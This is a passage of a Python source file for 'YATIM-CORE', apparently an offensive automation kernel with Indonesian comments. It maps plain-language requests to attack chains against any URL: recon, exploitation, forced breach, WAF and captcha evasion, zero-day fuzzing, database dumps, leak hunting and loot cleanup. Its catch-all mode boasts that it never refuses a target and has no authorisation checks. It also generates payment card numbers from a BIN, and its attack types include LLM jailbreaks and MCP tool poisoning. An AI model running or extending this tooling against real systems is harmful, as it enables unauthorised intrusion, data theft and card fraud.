    {"n": "unknown-hunt", "pat": r"(unknown|belum\s*diketahui|belum\s*ketahui|0day|zero[\s-]?day|fuzz|anomali|mutasi|baru\s*muncul|belum\s*ada|tak\s*dikenal|taksonomi\s*baru|cari\s*bug\s*baru)",
     "jobs": [("unknown", ["fuzz", "--target", "{target}", "--fast", "--threads", "5"])], "need": "url"},
    {"n": "force-breach", "pat": r"(paksa|tembus|jebol|sampai\s*tembus|sulit\s*ditembus|keras|force\s*web|gas\s*terus|jangan\s*berhenti|brute\s*force\s*web)",
     "jobs": [("force", ["--target", "{target}", "--rounds", "5", "--threads", "5"])], "need": "url"},
    {"n": "evasion-waf", "pat": r"(waf|bypass\s*waf|captcha|chapta|cloudflare|blocked\s*403|tanpa\s*browser|headless\s*bypass)",
     "jobs": [("evasion", ["evade", "--url", "{target}"])], "need": "url"},
    {"n": "auto-full", "pat": r"(full\s*auto|gas\s*semua|kerjakan\s*semua|lakukan\s*semua|apapun\s*bisa|semua\s*bisa)",
     "jobs": [("recon", ["--target", "{host}", "--stages", "dns,cert,subs,probe,report", "--fast", "--threads", "8"]),
              ("exploit", ["--target", "{target}", "--threads", "5", "--fast", "--chain"]),
              ("unknown", ["fuzz", "--target", "{target}", "--fast", "--threads", "4"]),
              ("clean", ["verify", "--path", "{loot}"])], "need": "url"},
    {"n": "mobile", "pat": r"(mobile|apk|ipa|android\s*app|ios\s*app|frida\s*hook|ssl\s*pin)",
     "jobs": [("black", ["system", "--target", "{raw_target}", "--type", "apk"])], "need": ""},
]
_SCEN_COMPILED = [{**s, "_re": re.compile(s["pat"], re.I)} for s in SCENARIOS]


def _ent_ctx(ent: Dict[str, Any], text: str, sess: Dict[str, Any]) -> Dict[str, Any]:
    # PRIORITAS: entity dari teks baru > session. Jangan biarkan session lama menimpa target baru.
    url = ent.get("url") or ""
    if not url and ent.get("domain"):
        url = "https://" + ent["domain"]
    if not url and ent.get("ip"):
        url = ent["ip"]
    if not url:
        url = sess.get("target") or ""
    host = _clean_host(url or ent.get("domain", ""))
    # raw target = first non-space token that looks like a path/url (for system deep)
    m = re.search(r"(https?://\S+|\S+\.(?:apk|ipa|bin|img|fw|elf|so|sol)|\S+\.\S+)", text or "")
    raw_target = _clean_url(m.group(1)) if m else host
    return {
        "target": url, "host": host, "raw_target": raw_target,
        "key": ent.get("key") or sess.get("key") or DEFAULT_KEY,
        "bin": ent.get("bin") or sess.get("bin") or "411111",
        "loot": sess.get("loot") or "./_loot",
        "query": ent.get("query") or ent.get("domain") or (text or "")[-60:],
        "brand": (ent.get("brand") or "microsoft").lower(),
        "lhost": ent.get("lhost") or ent.get("ip") or "127.0.0.1",
        "lport": ent.get("lport") or "4444",
        "file": ent.get("file") or "./_loot/data.bin",
        "server": "http://127.0.0.1:8000",
    }


def _guess_bug(text: str) -> str:
    t = (text or "").lower()
    table = [
        ("proto", "proto-pollution-client"), ("pollution", "proto-pollution-client"),
        ("clobber", "dom-clobbering"), ("xs-leak", "xs-leaks"), ("xs-search", "xs-search"),
        ("xs ", "xs-leaks"), ("postmessage", "postmessage-misconfig"), ("jsonp", "jsonp-hijack"),
        ("css", "css-exfil"), ("csti", "csti"), ("formula", "formula-injection"),
        ("ssi", "ssi-injection"), ("log4shell", "jndi-log4shell"), ("jndi", "jndi-log4shell"),
        ("spring", "spring-rce"), ("rapid", "http2-rapid-reset"), ("http/2", "http2-rapid-reset"),
        ("http2", "http2-rapid-reset"), ("cache", "cache-deception"), ("host header", "host-header-poison"),
        ("host-header", "host-header-poison"), ("email header", "email-header-inject"),
        ("kid", "jwt-kid-traversal"), ("jku", "jwt-jku-spoof"), ("weak secret", "jwt-weak-secret"),
        ("jwt", "jwt-kid-traversal"), ("pkce", "oauth-pkce-downgrade"), ("oauth", "oauth-pkce-downgrade"),
        ("saml", "saml-sig-strip"), ("fatigue", "mfa-fatigue"), ("otp", "otp-bruteforce"),
        ("puzzl", "session-puzzling"), ("bola", "bola-api"), ("bfla", "bfla-api"),
        ("grpc", "grpc-reflect-abuse"), ("graphql", "graphql-depth-dos"),
        ("imds", "imds-v2-bypass"), ("lambda", "lambda-env-leak"), ("adcs", "ad-cert-abuse-adcs"),
        ("relay", "ad-relay-ntlm"), ("rag", "llm-rag-poison"), ("hijack", "llm-tool-hijack"),
        ("jailbreak", "llm-jailbreak"), ("mcp", "mcp-tool-poison"), ("confusion", "supply-dependency-confusion"),
        ("workflow", "supply-workflow-inject"), ("reentrancy", "web3-reentrancy"),
        ("flashloan", "web3-flashloan-oracle"), ("pickle", "deser-pickle"),
        ("polyglot", "upload-polyglot"), ("second order", "sqli-second-order"),
    ]
    for k, v in table:
        if k in t:
            return v
    return "sqli"


def scenario_match(text: str, sess: Dict[str, Any]) -> Optional[Plan]:
    """Deterministic rule match for perfect coverage. Returns Plan or None."""
    ent = extract_entities(text)
    ctx = _ent_ctx(ent, text, sess)
    for s in _SCEN_COMPILED:
        m = s["_re"].search(text or "")
        if not m:
            continue
        # fill url from regex group if present
        gd = {k: v for k, v in (m.groupdict() or {}).items() if v}
        ctx2 = dict(ctx)
        ctx2.update(gd)
        ctx2["_bug"] = _guess_bug(text)
        # resolve target from group url if present
        if ctx2.get("url"):
            ctx2["target"] = _clean_url(ctx2["url"])
            ctx2["host"] = _clean_host(ctx2["url"])
        jobs: List[Job] = []
        for alias, tmpl in s["jobs"]:
            script = Registry.script(alias) or (alias + ".py")
            args = []
            for x in tmpl:
                try:
                    args.append(x.format(**ctx2) if "{" in x else x)
                except KeyError:
                    args.append(x)
            jobs.append(Job(alias, script, args, label=f"{s['n']}:{alias}"))
        # session touch
        try:
            if ctx2.get("target"):
                sess["target"] = ctx2["target"]
            if ctx2.get("key"):
                sess["key"] = ctx2["key"]
            Store.save_session(sess)
            Store.graph_add("scenario", s["n"], {"text": (text or "")[:200]})
        except Exception:
            pass
        return Plan(f"scenario:{s['n']}", jobs, ent, 25.0, [f"scenario {s['n']} matched"])
    return None


class IntentEngine:
    @staticmethod
    def score(text: str, sess: Dict[str, Any]) -> List[Tuple[float, Intent, Dict[str, Any]]]:
        t = text or ""
        ent = extract_entities(t)
        scored: List[Tuple[float, Intent, Dict[str, Any]]] = []
        tl = t.lower()
        for it in INTENTS:
            hits = sum(1 for pat in it.patterns if pat.search(t))
            if hits == 0:
                continue
            s = 10.0 + it.priority * -0.05 + hits * 3.0
            # entity bonus
            need_ok = 0
            for n in it.needs:
                if n == "url" and (ent.get("url") or sess.get("target")):
                    s += 4.0
                    need_ok += 1
                elif n == "domain" and (ent.get("domain") or ent.get("url")):
                    s += 4.0
                    need_ok += 1
                elif n == "bin" and (ent.get("bin") or sess.get("bin")):
                    s += 4.0
                    need_ok += 1
                elif n == "query" and ent.get("query"):
                    s += 4.0
                    need_ok += 1
                elif n == "query" and ent.get("domain"):
                    s += 1.5
                else:
                    s -= 0.5
            # exact alias bonus: "do pwn ..." etc
            if re.search(rf"(^|\s){re.escape(it.name)}(\s|$)", tl):
                s += 2.0
            scored.append((s, it, ent))
        scored.sort(key=lambda x: x[0], reverse=True)
        return scored

    @staticmethod
    def parse(text: str, sess: Dict[str, Any]) -> Optional[Plan]:
        # 1) deterministic scenario (perfect coverage) — first match wins
        sc = scenario_match(text, sess)
        if sc and sc.jobs:
            return sc
        # 2) scored intent engine
        scored = IntentEngine.score(text, sess)
        if not scored:
            # fallback autodetect (catch-all IN SCOPE)
            ent = extract_entities(text)
            if ent.get("url"):
                jobs = b_hunt(ent, sess, text)
                return Plan("auto-url", jobs, ent, 1.0, ["fallback url->hunt"])
            if ent.get("domain"):
                jobs = b_recon(ent, sess, text)
                return Plan("auto-domain", jobs, ent, 1.0, ["fallback domain->recon"])
            if ent.get("bin"):
                jobs = b_gen(ent, sess, text)
                return Plan("auto-bin", jobs, ent, 1.0, ["fallback bin->gen"])
            return None
        s, it, ent = scored[0]
        try:
            jobs = it.builder(dict(ent), sess, text)
        except Exception as e:
            jobs = []
            Audit.debug(f"builder {it.name} fail: {e}")
        notes = [f"matched {it.name} score={s:.1f}", f"entities={json.dumps(ent)[:300]}"]
        if len(scored) > 1:
            notes.append("runner-up=" + ",".join(f"{x[1].name}:{x[0]:.1f}" for x in scored[1:3]))
        # persist session touch
        try:
            Store.save_session(sess)
            Store.graph_add("intent", it.name, {"text": (text or "")[:200], "score": s})
        except Exception:
            pass
        return Plan(it.name, jobs, ent, s, notes)

    @staticmethod
    def parse_any(text: str, sess: Dict[str, Any]) -> Plan:
        """PERFECT catch-all: never returns None. Scenario -> intent -> total chain."""
        p = IntentEngine.parse(text, sess)
        if p and p.jobs:
            return p
        ent = extract_entities(text)
        ctx = _ent_ctx(ent, text, sess)
        url = ctx.get("target") or ctx.get("host") or ""
        if url:
            jobs = [Job("recon", "recon.py", ["--target", ctx["host"] or url, "--stages", "dns,cert,subs,probe,report", "--fast", "--threads", "8"], label="any:recon"),
                    Job("exploit", "yatim-exploit.py", ["--target", (url if url.startswith("http") else "https://" + url), "--threads", "5", "--fast"], label="any:exploit"),
                    Job("clean", "zeroleak.py", ["verify", "--path", ctx["loot"]], label="any:close")]
            return Plan("any:web", jobs, ent, 0.5, ["catch-all web chain"])
        if ctx.get("bin"):
            return Plan("any:pay", [Job("pay", "paytools.py", ["gen", "--bin", ctx["bin"], "--count", "5", "--min-score", "70"], label="any:pay")], ent, 0.5, ["catch-all pay"])
        # nothing identifiable -> capability help (never fail)
        return Plan("any:help", [Job("black", "yatim-black.py", ["capability"], label="any:capability")], ent, 0.1, ["catch-all -> capability map"])

    @staticmethod
    def explain(text: str, sess: Dict[str, Any]) -> Dict[str, Any]:
        scored = IntentEngine.score(text, sess)
        ent = extract_entities(text)
        plan = IntentEngine.parse(text, dict(sess))
        return {"text": text, "entities": ent,
                "ranked": [{"intent": it.name, "score": round(s, 2), "desc": it.desc} for s, it, _ in scored[:5]],
                "chosen": plan.intent if plan else None,
                "jobs": [j.pretty() for j in (plan.jobs if plan else [])],
                "notes": (plan.notes if plan else ["no match"])}

# ---------------------------------------------------------------- L4 planner
PROFILES: Dict[str, List[Tuple[str, List[str]]]] = {
    "quick": [("recon", ["--target", "{target}", "--stages", "dns,cert,subs,probe,report", "--fast", "--threads", "10"])],
    "web": [("hunt", ["--url", "{target}", "--threads", "25"]),
            ("pwn", ["--url", "{target}", "--stealth", "--threads", "30"]),
            ("db", ["--url", "{target}", "--mode", "all"])],
    "full": [("omni", ["--target", "{target}", "--all", "--key", "{key}"])],
    "stealth": [("pwn", ["--url", "{target}", "--stealth", "--threads", "10"])],
    "payment": [("pay", ["gen", "--bin", "{bin}", "--count", "3"])],
    "close": [("clean", ["verify", "--path", "{loot}"])],
    "unknown": [("unknown", ["fuzz", "--target", "{target}", "--fast", "--threads", "5"])],
    "force": [("force", ["--target", "{target}", "--rounds", "5", "--threads", "5"])],
    "auto": [("recon", ["--target", "{target}", "--stages", "dns,cert,subs,probe,report", "--fast", "--threads", "8"]),
             ("exploit", ["--target", "{target}", "--threads", "5", "--fast", "--chain"]),
             ("unknown", ["fuzz", "--target", "{target}", "--fast", "--threads", "4"]),
             ("clean", ["verify", "--path", "{loot}"])],
}

class Planner:
    @staticmethod
    def from_profile(name: str, sess: Dict[str, Any], overrides: Optional[Dict[str, Any]] = None) -> Optional[Plan]:
        tpl = PROFILES.get(name)
        if not tpl:
            return None
        ctx = {"target": sess.get("target") or "", "key": sess.get("key") or DEFAULT_KEY,
               "loot": sess.get("loot") or "./_loot", "bin": sess.get("bin") or "411111"}
        if overrides:
            ctx.update({k: v for k, v in overrides.items() if v})
        jobs: List[Job] = []
        for alias, args in tpl:
            script = Registry.script(alias) or (alias + ".py")
            fmted = []
            for x in args:
                try:
                    fmted.append(x.format(**ctx) if "{" in x else x)
                except KeyError:
                    fmted.append(x)
            jobs.append(Job(alias, script, fmted, label=f"{name}:{alias}"))
        return Plan(f"profile:{name}", jobs, dict(ctx), 10.0, [f"profile {name} x{len(jobs)}"])

    @staticmethod
    def from_batch_file(path: str, sess: Dict[str, Any]) -> Tuple[Optional[Plan], str]:
        p = Path(path)
        if not p.exists():
            return None, f"not found: {path}"
        lines = [x.strip() for x in p.read_text(encoding="utf-8").splitlines()
                 if x.strip() and not x.strip().startswith("#")]
        jobs: List[Job] = []
        notes: List[str] = []
        for i, ln in enumerate(lines, 1):
            pl = IntentEngine.parse(ln, dict(sess))
            if not pl or not pl.jobs:
                notes.append(f"L{i} no-match: {ln[:80]}")
                continue
            for j in pl.jobs:
                j.label = f"L{i}:{j.label or j.script}"
                jobs.append(j)
        # sync touched session target back
        try:
            Store.save_session(sess)
        except Exception:
            pass
        return Plan("batch", jobs, {}, 5.0, notes or [f"{len(jobs)} jobs from {len(lines)} lines"]), ""

# ---------------------------------------------------------------- L5 governor + L6 executor
class Governor:
    def __init__(self, workers: int = 3, timeout: int = DEFAULT_TIMEOUT, retries: int = 0, rate_rps: float = 8.0):
        self.workers = max(1, min(MAX_WORKERS_HARD, workers))
        self.timeout = timeout
        self.retries = max(0, retries)
        self.rate_rps = max(0.5, rate_rps)
        self._last: float = 0.0
    def gate(self) -> None:
        try:
            min_gap = 1.0 / self.rate_rps
            now = time.time()
            dt = now - self._last
            if dt < min_gap:
                time.sleep(min_gap - dt)
            self._last = time.time()
        except Exception:
            pass

class Executor:
    def __init__(self, gov: Governor):
        self.gov = gov
    def run_one(self, job: Job, dry: bool = False) -> ExecResult:
        cmd = [sys.executable, str(ROOT / job.script)] + list(job.args)
        Audit.log(f"RUN [{job.label or job.alias}] python {job.script} {' '.join(job.args)}".strip())
        Store.journal_append({"kind": "start", "intent": job.label, "script": job.script, "args": job.args, "dry": dry})
        if dry:
            print(f"[DRY] {job.pretty()}")
            return ExecResult(job, 0, "", "", 1, True)
        attempts = 0
        last: ExecResult = ExecResult(job, 1, "", "no attempt", 0)
        tries = 1 + max(self.gov.retries, job.retries)
        for a in range(1, tries + 1):
            attempts = a
            self.gov.gate()
            try:
                p = subprocess.run(cmd, cwd=str(ROOT), capture_output=True, text=True, timeout=job.timeout or self.gov.timeout)
                out = (p.stdout or "")[-5000:]
                err = (p.stderr or "")[-2500:]
                if out:
                    print(out)
                if p.returncode != 0 and err:
                    print(err, file=sys.stderr)
                last = ExecResult(job, p.returncode, out, err, a)
                Store.journal_append({"kind": "done", "label": job.label, "script": job.script, "rc": p.returncode, "attempt": a})
                if p.returncode == 0:
                    break
                if a < tries:
                    time.sleep(min(8, 2 ** a))
            except subprocess.TimeoutExpired:
                last = ExecResult(job, 124, "", "timeout", a)
                Store.journal_append({"kind": "timeout", "label": job.label, "attempt": a})
            except Exception as e:
                last = ExecResult(job, 1, "", str(e)[:500], a)
        try:
            Store.graph_add("exec", job.script, {"label": job.label, "rc": last.rc})
        except Exception:
            pass
        return last
    def run_plan(self, plan: Plan, dry: bool = False, parallel: bool = False,
                 continue_on_fail: bool = False, auto_verify: bool = True,
                 sess: Optional[Dict[str, Any]] = None) -> int:
        Audit.log(f"PLAN {plan.intent} jobs={len(plan.jobs)} parallel={parallel}")
        for n in plan.notes:
            Audit.debug(n)
        for j in plan.jobs:
            Audit.debug(f"  - {j.pretty()}")
        results: List[ExecResult] = []
        if parallel and len(plan.jobs) > 1:
            with cf.ThreadPoolExecutor(max_workers=min(self.gov.workers, len(plan.jobs))) as ex:
                futs = [ex.submit(self.run_one, j, dry) for j in plan.jobs]
                for f in cf.as_completed(futs):
                    try:
                        results.append(f.result())
                    except Exception as e:
                        Audit.log(f"worker fail: {e}")
        else:
            for j in plan.jobs:
                r = self.run_one(j, dry)
                results.append(r)
                if r.rc != 0 and not continue_on_fail:
                    Audit.log(f"stop on fail rc={r.rc} ({j.label})")
                    break
        ok = sum(1 for r in results if r.rc == 0)
        Audit.log(f"DONE {plan.intent} {ok}/{len(results)} ok")
        if not dry and auto_verify and (sess is not None):
            try:
                loot = sess.get("loot", "./_loot")
                self.run_one(Job("clean", "zeroleak.py", ["verify", "--path", loot], label="close-verify"), False)
            except Exception:
                pass
        return 0 if ok == len(results) and results else 1

# ---------------------------------------------------------------- CLI handlers (table dispatch, no ladder)
def _gov_from(a: argparse.Namespace, cfg: Dict[str, Any]) -> Governor:
    return Governor(workers=getattr(a, "workers", None) or cfg.get("workers", 3),
                    timeout=getattr(a, "timeout", None) or cfg.get("timeout", DEFAULT_TIMEOUT),
                    retries=getattr(a, "retries", None) if getattr(a, "retries", None) is not None else cfg.get("retries", 0),
                    rate_rps=cfg.get("rate_rps", 8.0))

def h_list(a, sess, cfg) -> int:
    print(f"YATIM-CORE v{VERSION} — 1 kalimat jalan.")
    print(_ptable(["Intent", "Butuh", "Fungsi"],
                  [[it.name, ",".join(it.needs) or "-", it.desc]
                   for it in sorted(INTENTS, key=lambda x: x.priority)],
                  "Intents"))
    print(_ptable(["Alias", "Script", "Fungsi"],
                  [[r["alias"], r["script"], r["desc"]] for r in Registry.validate()],
                  f"Tools ({len(Registry.validate())})"))
    print(_ptable(["Profile", "Jobs", "Chain"],
                  [[k, str(len(jobs)), " -> ".join(x[0] for x in jobs)]
                   for k, jobs in PROFILES.items()],
                  "Profiles"))
    print(_ptable(["Scenario", "Jobs", "Ketik"],
                  [[s["n"], ">".join(j[0] for j in s["jobs"]),
                    {"exploit-web": "exploit web URL", "recon-surface": "recon domain D",
                     "bug-newest": "cek bug baru URL", "unknown-hunt": "fuzz URL cari 0day",
                     "force-breach": "paksa URL tembus"}.get(s["n"], s["n"])]
                   for s in SCENARIOS if s["n"] in (
                       "exploit-web", "recon-surface", "sqli", "xss", "bug-newest",
                       "unknown-hunt", "force-breach", "pay-gen", "leak-hunt",
                       "full-chain", "report", "combo-chain")],
                  f"Scenarios inti (12 dari {len(SCENARIOS)})"))
    print("Contoh:")
    print("  python yatim-core.py do \"exploit web https://example.com\" --dry")
    print("  python yatim-core.py hunt \"cek celah di URL\" --dry")
    print(f"Session: {json.dumps(sess)}")
    return 0

def h_explain(a, sess, cfg) -> int:
    info = IntentEngine.explain(a.text, sess)
    print(json.dumps(info, indent=2))
    return 0

def h_do(a, sess, cfg) -> int:
    plan = IntentEngine.parse(a.text, sess)
    if not plan or not plan.jobs:
        print(f"no intent match: {a.text}", file=sys.stderr)
        print("coba: " + " | ".join(["recon target example.com", "hack situs https://example.com",
              "exploit web https://example.com", "generate kartu bin 411111",
              "dump database https://example.com", "cari leak query X", "full chain https://example.com"]), file=sys.stderr)
        return 2
    if getattr(a, "explain_only", False):
        print(json.dumps({"intent": plan.intent, "jobs": [j.pretty() for j in plan.jobs],
                          "entities": plan.entities, "notes": plan.notes}, indent=2))
        return 0
    extra = [x for x in (getattr(a, "extra", None) or []) if x != "--"]
    if extra:
        # append passthrough to every job (rare) or last job
        plan.jobs[-1].args += extra
    gov = _gov_from(a, cfg)
    ex = Executor(gov)
    return ex.run_plan(plan, dry=bool(getattr(a, "dry", False) or cfg.get("dry", False)),
                       parallel=False, continue_on_fail=False,
                       auto_verify=(not getattr(a, "no_verify", False)) and cfg.get("auto_verify", True),
                       sess=sess)

def h_hunt(a, sess, cfg) -> int:
    """Autonomous: parse -> always a plan -> run. Never refuses a target name."""
    text = getattr(a, "text", None) or ""
    plan = IntentEngine.parse_any(text, sess)
    if getattr(a, "explain_only", False):
        print(json.dumps({"intent": plan.intent, "jobs": [j.pretty() for j in plan.jobs],
                          "entities": plan.entities, "notes": plan.notes}, indent=2))
        return 0
    gov = _gov_from(a, cfg)
    ex = Executor(gov)
    return ex.run_plan(plan, dry=bool(getattr(a, "dry", False)),
                       parallel=bool(getattr(a, "parallel", False)),
                       continue_on_fail=True,
                       auto_verify=(not getattr(a, "no_verify", False)) and cfg.get("auto_verify", True),
                       sess=sess)


def h_ask(a, sess, cfg) -> int:
    """Mode auto: brief apapun -> always produce a runnable plan (explain default)."""
    text = " ".join([getattr(a, "text", None) or ""] + [x for x in (getattr(a, "extra", None) or []) if x != "--"]).strip()
    plan = IntentEngine.parse_any(text, sess)
    info = {"input": text, "routed": plan.intent, "jobs": [j.pretty() for j in plan.jobs],
            "entities": plan.entities, "notes": plan.notes}
    print(json.dumps(info, indent=2))
    if getattr(a, "run", False):
        gov = _gov_from(a, cfg)
        ex = Executor(gov)
        return ex.run_plan(plan, dry=bool(getattr(a, "dry", False)), parallel=False,
                           continue_on_fail=True,
                           auto_verify=(not getattr(a, "no_verify", False)) and cfg.get("auto_verify", True),
                           sess=sess)
    return 0


def h_anyrun(a, sess, cfg) -> int:
    """Perfect: apapun -> RUN. Scenario -> intent -> catch-all web chain."""
    text = " ".join([getattr(a, "text", None) or ""] + [x for x in (getattr(a, "extra", None) or []) if x != "--"]).strip()
    plan = IntentEngine.parse_any(text, sess)
    gov = _gov_from(a, cfg)
    ex = Executor(gov)
    return ex.run_plan(plan, dry=bool(getattr(a, "dry", False)),
                       parallel=bool(getattr(a, "parallel", False)),
                       continue_on_fail=True,
                       auto_verify=(not getattr(a, "no_verify", False)) and cfg.get("auto_verify", True),
                       sess=sess)


def h_scenarios(a, sess, cfg) -> int:
    print(f"SCENARIOS v{VERSION} ({len(SCENARIOS)} deterministic rules -> ~unlimited phrasing):")
    for s in SCENARIOS:
        print(f"  {s['n']:16} need={s.get('need','') or '-':8} jobs={'>'.join(j[0] for j in s['jobs'])}")
        print(f"      /{s['pat'][:100]}/")
    print("\nANY input that matches nothing -> catch-all web chain (recon+exploit+close). No refusal.")
    return 0


def h_run(a, sess, cfg) -> int:
    tgt = getattr(a, "target", None) or sess.get("target")
    if not tgt:
        print("need --target", file=sys.stderr)
        return 2
    sess["target"] = tgt
    if getattr(a, "key", None):
        sess["key"] = a.key
    Store.save_session(sess)
    plan = Planner.from_profile(a.profile, sess)
    if not plan:
        print(f"unknown profile {a.profile}, avail={','.join(PROFILES)}", file=sys.stderr)
        return 2
    gov = _gov_from(a, cfg)
    ex = Executor(gov)
    return ex.run_plan(plan, dry=bool(getattr(a, "dry", False)),
                       parallel=bool(getattr(a, "parallel", False)),
                       continue_on_fail=bool(getattr(a, "continue_on_fail", False)),
                       auto_verify=(not getattr(a, "no_verify", False)) and cfg.get("auto_verify", True),
                       sess=sess)

def h_batch(a, sess, cfg) -> int:
    plan, err = Planner.from_batch_file(a.file, sess)
    if not plan:
        print(err or "batch empty", file=sys.stderr)
        return 2
    if not plan.jobs:
        print("0 jobs. notes:", "; ".join(plan.notes), file=sys.stderr)
        return 2
    gov = _gov_from(a, cfg)
    ex = Executor(gov)
    return ex.run_plan(plan, dry=bool(getattr(a, "dry", False)),
                       parallel=bool(getattr(a, "parallel", False)),
                       continue_on_fail=bool(getattr(a, "continue_on_fail", False)),
                       auto_verify=(not getattr(a, "no_verify", False)) and cfg.get("auto_verify", True),
                       sess=sess)

def h_sched(a, sess, cfg) -> int:
    rest = [x for x in (getattr(a, "rest", None) or []) if x != "--"]
    if not rest:
        print("need command after --  contoh: sched --every 300 -- do \"recon target example.com\"", file=sys.stderr)
        return 2
    every = max(5, getattr(a, "every", 300))
    loops = getattr(a, "loops", 0) or 0
    timeout = getattr(a, "timeout", DEFAULT_TIMEOUT)
    i = 0
    Audit.log(f"SCHED every={every}s loops={'inf' if loops==0 else loops} cmd={' '.join(rest)}")
    try:
        while True:
            i += 1
            Audit.log(f"TICK {i}")
            try:
                subprocess.run([sys.executable, str(ROOT / "yatim-core.py")] + rest,
                               cwd=str(ROOT), timeout=timeout)
            except Exception as e:
                Audit.log(f"tick fail: {e}")
            if loops > 0 and i >= loops:
                break
            time.sleep(every)
    except KeyboardInterrupt:
        Audit.log("sched stop")
    return 0

def h_plugin(a, sess, cfg) -> int:
    if getattr(a, "list", False) or not getattr(a, "run", None):
        print(f"REGISTRY v{VERSION}")
        for r in Registry.validate():
            print(f"  [{('OK ' if r['exists'] else 'MISS')}] {r['alias']:8} {r['script']:15} # {r['desc']}")
        extra = Registry.discover_tools_dir()
        print(f"\ntools/ : {len(extra)} files")
        for f in extra[:40]:
            print(f"  {f}")
        print("\nintents:")
        for it in sorted(INTENTS, key=lambda x: x.priority):
            print(f"  {it.name:12} {[p.pattern[:70] for p in it.patterns][0]}")
        return 0
    alias = a.run
    script = Registry.script(alias)
    pt = [x for x in (getattr(a, "passthrough", None) or []) if x != "--"]
    if script:
        gov = _gov_from(a, cfg)
        ex = Executor(gov)
        return ex.run_one(Job(alias, script, pt, label=f"plugin:{alias}"),
                          dry=bool(getattr(a, "dry", False))).rc
    cand = ROOT / alias
    if cand.exists():
        gov = _gov_from(a, cfg)
        ex = Executor(gov)
        return ex.run_one(Job(alias, alias, pt, label=f"direct:{alias}"),
                          dry=bool(getattr(a, "dry", False))).rc
    print(f"unknown plugin {alias}", file=sys.stderr)
    return 2

def h_graph(a, sess, cfg) -> int:
    if getattr(a, "add", None):
        raw = a.add
        kind, _, val = raw.partition(":")
        if not val:
            kind, val = "note", raw
        Store.graph_add(kind.strip() or "note", val.strip())
        print("added")
        return 0
    if getattr(a, "clear", False):
        Store.save_graph({"nodes": [], "edges": []})
        print("cleared")
        return 0
    g = Store.load_graph()
    nodes = g.get("nodes", [])
    q = (getattr(a, "search", None) or "").lower()
    if q:
        nodes = [n for n in nodes if q in json.dumps(n, ensure_ascii=False).lower()]
    lim = getattr(a, "limit", 30) or 30
    print(f"NODES {len(nodes)} (show {min(lim,len(nodes))}):")
    for n in nodes[-lim:]:
        print(f"  [{n.get('ts')}] {n.get('kind')}: {str(n.get('value'))[:140]}")
    return 0

def h_session(a, sess, cfg) -> int:
    if getattr(a, "set_target", None):
        sess["target"] = a.set_target
    if getattr(a, "set_key", None):
        sess["key"] = a.set_key
    if getattr(a, "set_loot", None):
        sess["loot"] = a.set_loot
    if getattr(a, "set_bin", None):
        sess["bin"] = a.set_bin
    if getattr(a, "clear", False):
        sess = {"target": None, "key": DEFAULT_KEY, "loot": "./_loot", "bin": "411111"}
    Store.save_session(sess)
    print(json.dumps(sess, indent=2))
    return 0

def h_call(a, sess, cfg) -> int:
    script = Registry.script(a.tool)
    if not script:
        print(f"unknown tool {a.tool}", file=sys.stderr)
        return 2
    pt = [x for x in (getattr(a, "passthrough", None) or []) if x != "--"]
    gov = _gov_from(a, cfg)
    ex = Executor(gov)
    return ex.run_one(Job(a.tool, script, pt, label=f"call:{a.tool}"),
                      dry=bool(getattr(a, "dry", False))).rc

def h_metrics(a, sess, cfg) -> int:
    jr = Store.journal_read(limit=500)
    g = Store.load_graph()
    ok = sum(1 for r in jr if r.get("kind") == "done" and r.get("rc") == 0)
    fail = sum(1 for r in jr if r.get("kind") == "done" and r.get("rc") not in (0, None))
    by_script: Dict[str, int] = {}
    for r in jr:
        if r.get("script"):
            by_script[r["script"]] = by_script.get(r["script"], 0) + 1
    out = {"journal": len(jr), "ok": ok, "fail": fail,
           "graph_nodes": len(g.get("nodes", [])),
           "by_script": by_script, "last": jr[-5:] if jr else []}
    print(json.dumps(out, indent=2))
    return 0

def h_validate(a, sess, cfg) -> int:
    rows = Registry.validate()
    missing = [r for r in rows if not r["exists"]]
    print(f"TOOLS {len(rows)-len(missing)}/{len(rows)} present")
    for r in rows:
        print(f"  [{'OK ' if r['exists'] else 'MISS'}] {r['script']}")
    try:
        import py_compile
        py_compile.compile(str(Path(__file__)), doraise=True)
        print("self compile: OK")
    except Exception as e:
        print(f"self compile: FAIL {e}", file=sys.stderr)
        return 1
    print(f"session: {json.dumps(sess)[:200]}")
    print(f"config: {json.dumps(cfg)[:200]}")
    return 0 if not missing else 1

def h_shell(a, sess, cfg) -> int:
    print(f"yatim-core v{VERSION} shell. natural saja, exit keluar, --dry toggle simulasi.")
    dry = bool(getattr(a, "dry", False))
    gov = _gov_from(a, cfg)
    ex = Executor(gov)
    while True:
        try:
            t = input("yatim> ").strip()
        except (EOFError, KeyboardInterrupt):
            print("\nbye")
            break
        if not t:
            continue
        if t.lower() in ("exit", "quit", "q"):
            break
        if t == "--dry":
            dry = not dry
            print(f"dry={dry}")
            continue
        if t in ("list", "help", "?"):
            h_list(a, sess, cfg)
            continue
        plan = IntentEngine.parse(t, sess)
        if not plan or not plan.jobs:
            print("no match. coba: recon target X | hack situs URL | generate kartu bin X")
            continue
        print(f"[{plan.intent} score={plan.score:.1f}]")
        for j in plan.jobs:
            print(f"  - {j.pretty()}")
        r = ex.run_plan(plan, dry=dry, parallel=False, continue_on_fail=False,
                        auto_verify=(not dry) and cfg.get("auto_verify", True), sess=sess)
        print(f"rc={r}")
    return 0

HANDLERS: Dict[str, Callable[..., int]] = {
    "list": h_list, "explain": h_explain, "do": h_do, "run": h_run,
    "batch": h_batch, "sched": h_sched, "plugin": h_plugin, "graph": h_graph,
    "session": h_session, "call": h_call, "metrics": h_metrics,
    "validate": h_validate, "shell": h_shell,
    "hunt": h_hunt, "ask": h_ask, "anything": h_anyrun, "scenarios": h_scenarios,
}

# ---------------------------------------------------------------- parser
def _add_common(s: argparse.ArgumentParser, with_workers: bool = False) -> None:
    s.add_argument("--dry", action="store_true", help="print only, no exec")
    s.add_argument("--verbose", action="store_true", help="debug log")
    if with_workers:
        s.add_argument("--workers", type=int, default=None)
        s.add_argument("--timeout", type=int, default=None)
        s.add_argument("--retries", type=int, default=None)
        s.add_argument("--parallel", action="store_true")
        s.add_argument("--continue-on-fail", action="store_true")
        s.add_argument("--no-verify", action="store_true")

def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(prog="yatim-core.py", description=f"YATIM-CORE v{VERSION} universal ops kernel")
    p.add_argument("--dry", action="store_true", help="global dry")
    p.add_argument("--verbose", action="store_true", help="debug")
    sub = p.add_subparsers(dest="cmd", required=True)

    s = sub.add_parser("list", help="capability + registry map")
    s.set_defaults(fn=h_list)

    s = sub.add_parser("explain", help='scoring tanpa eksekusi: explain "hack situs ..."')
    s.add_argument("text")
